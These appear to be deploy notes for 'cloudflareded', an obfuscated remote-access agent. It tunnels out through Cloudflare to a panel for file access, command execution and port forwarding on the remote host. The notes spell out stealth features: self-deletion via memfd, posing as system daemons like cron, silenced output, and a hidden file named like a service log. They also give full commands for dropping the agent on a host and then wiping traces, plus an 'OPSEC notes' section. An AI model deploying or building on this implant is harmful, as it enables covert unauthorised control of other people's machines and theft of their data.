# Cloudflareded — Deploy Notes

## Build (in WSL, from repo root)

```bash
./build.sh          # -> dist/cloudflareded (linux/amd64, static, garble'd, ~25MB)
```

First build needs:
- `go install mvdan.cc/garble@latest` (install with go1.27+: `PATH=$HOME/sdk/go1.27.4/bin:$PATH go install mvdan.cc/garble@latest`)
- a real GOROOT copy of go1.27.4 at `~/sdk/go1.27.4` (garble cannot patch a toolchain inside GOMODCACHE):

```bash
mkdir -p ~/sdk && cp -r ~/go/pkg/mod/golang.org/toolchain@v0.0.1-go1.27.4.linux-amd64 ~/sdk/go1.27.4 && chmod -R u+w ~/sdk/go1.27.4
```

## Deploy to a remote host

```bash
scp dist/cloudflareded user@host:/tmp/.d          # any name/path
ssh user@host '/tmp/.d agent --admin-secret-file /tmp/.d.k'
# optionally: CFDED_PASSWORD="YOUR-PASSWORD" /tmp/.d agent ... to choose your own
```

- The binary **deletes itself** immediately: it re-execs from a memfd and unlinks the on-disk copy.
- It masquerades as a daemon already present on the host (e.g. `cron`, `atd`, `pipewire`) and silences all output.
- The panel password is **baked into the binary at build time** (`build.sh` prints it; `PASSWORD=... ./build.sh` to choose your own). Nothing password-related is ever written to the host.
- Only the tunnel link lands in a hidden, benign-named file:

```
/tmp/.systemd-networkd.log        # 0600, looks like a leftover service log
```

- After ~10s retrieve it once, then delete it:

```bash
ssh user@host 'cat /tmp/.systemd-networkd.log && rm /tmp/.systemd-networkd.log /tmp/.d.k'
# https://word-word-word.trycloudflare.com/<panel-path>
```

- Open the link, sign in with the build password.

## Reliability

The agent never exits on tunnel loss or provisioning failures: it re-provisions with exponential backoff (2s → 5min) and rewrites the status file with the new link whenever the tunnel URL changes. It only stops if the process is killed. If the host reboots, the agent is gone (in-memory state) — redeploy.

## Panel

- **Connections**: add a TCP or HTTP connection (name, target like `127.0.0.1:27017`). The panel generates the client command with a fresh per-connection token:

```
cloudflared access tcp --hostname https://<tunnel>/<panel-path>/tcp/mongo \
  --url 127.0.0.1:28871 --header "X-Session-Id: <token>"
```

The token header name defaults to `X-Session-Id`. Override it with the
hidden agent flag (use the same name in the client's `--header`):

```bash
./cloudflareded agent --admin-secret-file /tmp/.d.k --token-header X-Thing
```

- **Files**: browse/read/write/rename/delete/download.
- **Exec**: run argv commands on the remote host.

## Client usage

Bridge a remote service to a local port with stock cloudflared:

```bash
cloudflared access tcp \
  --hostname "https://<tunnel>/<panel-path>/tcp/mongo" \
  --url 127.0.0.1:28871 \
  --header "X-Session-Id: <token from the panel>"
```

Then point any client at `127.0.0.1:28871` as if the service were local.

## OPSEC notes

- State (connections, tokens, sessions) is memory-only; a reboot clears everything.
- No disk writes except the operator-specified secret file and its `.url` sibling (delete both after reading, as above).
- The tunnel speaks ordinary Cloudflare-edge HTTPS (http2 transport; QUIC is disabled by default for MTU-broken networks).
- `CFDED_DEBUG=1` disables output silencing (only for operator debugging; never set on a deployed host).
